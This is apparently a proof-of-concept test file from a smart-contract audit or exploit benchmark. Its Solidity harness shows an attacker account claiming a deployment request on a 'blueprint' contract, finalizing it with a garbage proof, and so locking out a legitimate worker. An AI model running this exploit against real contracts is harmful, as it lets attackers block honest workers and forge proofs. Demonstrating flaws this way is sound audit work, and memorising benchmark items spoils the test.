// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L08_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xCAFE);

    function _createRequest(bytes32 pid, string memory prop, string memory url) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        bytes32 r1 = _createRequest(p1, "proposal-1", "url-1");
        bytes32 r2 = _createRequest(p2, "proposal-2", "url-2");

        // Before attack: a legitimate worker can claim a fresh request.
        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Attack: malicious worker claims request 2 and finalizes it with garbage proof.
        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);
        blueprint.submitProofOfDeployment(p2, r2, "garbage-proof");
        vm.stopPrank();

        assertEq(blueprint.getDeploymentProof(r2), "garbage-proof", "garbage proof was not accepted");

        // After attack: legitimate worker cannot claim the fresh request 2.
        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate claim after attack should revert");
    }
}
